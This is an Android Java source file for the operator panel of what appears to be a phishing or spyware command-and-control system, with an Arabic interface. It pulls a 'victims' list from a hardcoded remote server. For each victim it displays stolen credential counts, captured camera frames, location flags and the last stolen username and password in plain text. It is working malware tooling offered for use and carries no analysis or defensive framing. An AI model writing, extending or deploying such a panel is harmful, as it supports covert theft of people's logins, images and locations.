package com.panel.c2;

import android.content.Intent;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.view.Gravity;
import android.view.ViewGroup;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import androidx.appcompat.app.AppCompatActivity;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Collections;
import java.util.Date;
import java.util.List;
import java.util.Locale;

public class VictimsActivity extends AppCompatActivity {
    private static final String SERVER = "https://seh-4nqf.onrender.com";
    private final Handler ui = new Handler(Looper.getMainLooper());
    private LinearLayout listView;
    private TextView countView;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);

        ScrollView scroll = new ScrollView(this);
        scroll.setBackgroundColor(Color.parseColor("#0A0A0C"));

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setPadding(36, 36, 36, 36);

        LinearLayout headerRow = new LinearLayout(this);
        headerRow.setOrientation(LinearLayout.HORIZONTAL);
        headerRow.setGravity(Gravity.CENTER_VERTICAL);

        Button backBtn = new Button(this);
        backBtn.setText("رجوع");
        backBtn.setTextColor(Color.WHITE);
        backBtn.setBackgroundColor(Color.parseColor("#2C2C2E"));
        backBtn.setOnClickListener(v -> finish());
        headerRow.addView(backBtn);

        TextView title = new TextView(this);
        title.setText("  الضحايا");
        title.setTextColor(Color.WHITE);
        title.setTextSize(22);
        title.setTypeface(null, Typeface.BOLD);
        headerRow.addView(title);

        root.addView(headerRow);

        countView = new TextView(this);
        countView.setText("جاري التحميل...");
        countView.setTextColor(Color.parseColor("#8E8E93"));
        countView.setTextSize(13);
        countView.setPadding(0, 16, 0, 16);
        root.addView(countView);

        Button refresh = new Button(this);
        refresh.setText("تحديث");
        refresh.setTextColor(Color.WHITE);
        refresh.setBackgroundColor(Color.parseColor("#0A84FF"));
        refresh.setOnClickListener(v -> loadVictims());
        root.addView(refresh);

        listView = new LinearLayout(this);
        listView.setOrientation(LinearLayout.VERTICAL);
        listView.setPadding(0, 20, 0, 0);
        root.addView(listView);

        scroll.addView(root);
        setContentView(scroll);

        loadVictims();
    }

    @Override
    protected void onResume() {
        super.onResume();
        loadVictims();
    }

    private void loadVictims() {
        listView.removeAllViews();
        countView.setText("جاري التحميل...");

        new Thread(() -> {
            try {
                String resp = httpGet(SERVER + "/api/victims");
                JSONArray arr = new JSONArray(resp);
                ui.post(() -> renderVictims(arr));
            } catch (Exception e) {
                ui.post(() -> {
                    countView.setText("تعذر الاتصال");
                    listView.removeAllViews();
                    TextView t = new TextView(this);
                    t.setText("تعذر الاتصال بالسيرفر\nتأكد من الرابط في الكود");
                    t.setTextColor(Color.parseColor("#FF4444"));
                    t.setTextSize(14);
                    t.setGravity(Gravity.CENTER);
                    t.setPadding(0, 40, 0, 0);
                    listView.addView(t);
                });
            }
        }).start();
    }

    private void renderVictims(JSONArray arr) {
        listView.removeAllViews();
        countView.setText(arr.length() + " ضحية");

        try {
            if (arr.length() == 0) {
                TextView empty = new TextView(this);
                empty.setText("لا يوجد ضحايا بعد");
                empty.setTextColor(Color.parseColor("#8E8E93"));
                empty.setTextSize(14);
                empty.setGravity(Gravity.CENTER);
                empty.setPadding(0, 40, 0, 0);
                listView.addView(empty);
                return;
            }

            List<JSONObject> sorted = new ArrayList<>();
            for (int i = 0; i < arr.length(); i++) {
                sorted.add(arr.getJSONObject(i));
            }
            Collections.sort(sorted, (a, b) ->
                    Long.compare(b.optLong("created", 0), a.optLong("created", 0)));

            for (JSONObject v : sorted) {
                String id = v.getString("id");
                String type = v.optString("type", "camera");
                int creds = v.getInt("credsCount");
                int frames = v.getInt("framesCount");
                boolean hasLoc = v.optBoolean("hasLocation", false);
                long created = v.optLong("created", System.currentTimeMillis());

                GradientDrawable bg = new GradientDrawable();
                bg.setColor(Color.parseColor("#141417"));
                bg.setCornerRadius(24);
                bg.setStroke(2, Color.parseColor("#0A84FF"));

                LinearLayout card = new LinearLayout(this);
                card.setOrientation(LinearLayout.VERTICAL);
                card.setBackground(bg);
                card.setPadding(28, 28, 28, 28);

                LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                        ViewGroup.LayoutParams.MATCH_PARENT,
                        ViewGroup.LayoutParams.WRAP_CONTENT);
                lp.setMargins(0, 0, 0, 20);
                card.setLayoutParams(lp);

                TextView typeView = new TextView(this);
                typeView.setText("النوع: " + type);
                typeView.setTextColor(Color.parseColor("#0A84FF"));
                typeView.setTextSize(13);
                typeView.setTypeface(null, Typeface.BOLD);
                card.addView(typeView);

                TextView idView = new TextView(this);
                idView.setText("ID: " + id);
                idView.setTextColor(Color.WHITE);
                idView.setTextSize(15);
                idView.setPadding(0, 8, 0, 0);
                card.addView(idView);

                TextView dateView = new TextView(this);
                dateView.setText("التاريخ: " + new SimpleDateFormat("dd/MM HH:mm", Locale.getDefault())
                        .format(new Date(created)));
                dateView.setTextColor(Color.parseColor("#8E8E93"));
                dateView.setTextSize(12);
                dateView.setPadding(0, 6, 0, 0);
                card.addView(dateView);

                StringBuilder summary = new StringBuilder();
                summary.append("بيانات: ").append(creds).append("  |  صور: ").append(frames);
                if (hasLoc) summary.append("  |  📍 موقع");
                TextView summaryView = new TextView(this);
                summaryView.setText(summary.toString());
                summaryView.setTextColor(Color.WHITE);
                summaryView.setTextSize(14);
                summaryView.setPadding(0, 12, 0, 0);
                card.addView(summaryView);

                if (v.has("lastCred") && !v.isNull("lastCred")) {
                    JSONObject lc = v.getJSONObject("lastCred");
                    TextView credView = new TextView(this);
                    credView.setText("👤 " + lc.optString("u", "-") + "\n🔑 " + lc.optString("p", "-"));
                    credView.setTextColor(Color.parseColor("#FFAA00"));
                    credView.setTextSize(13);
                    credView.setPadding(0, 10, 0, 0);
                    card.addView(credView);
                }

                Button open = new Button(this);
                open.setText("عرض الضحية");
                open.setBackgroundColor(Color.parseColor("#34C759"));
                open.setTextColor(Color.WHITE);
                open.setOnClickListener(x -> {
                    Intent i2 = new Intent(VictimsActivity.this, VictimActivity.class);
                    i2.putExtra("id", id);
                    startActivity(i2);
                });
                card.addView(open);

                listView.addView(card);
            }
        } catch (Exception e) { e.printStackTrace(); }
    }

    private String httpGet(String urlStr) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(urlStr).openConnection();
        c.setRequestMethod("GET");
        c.setConnectTimeout(10000);
        c.setReadTimeout(10000);
        BufferedReader r = new BufferedReader(
                new InputStreamReader(c.getInputStream(), StandardCharsets.UTF_8));
        StringBuilder sb = new StringBuilder();
        String line;
        while ((line = r.readLine()) != null) sb.append(line);
        r.close();
        return sb.toString();
    }
}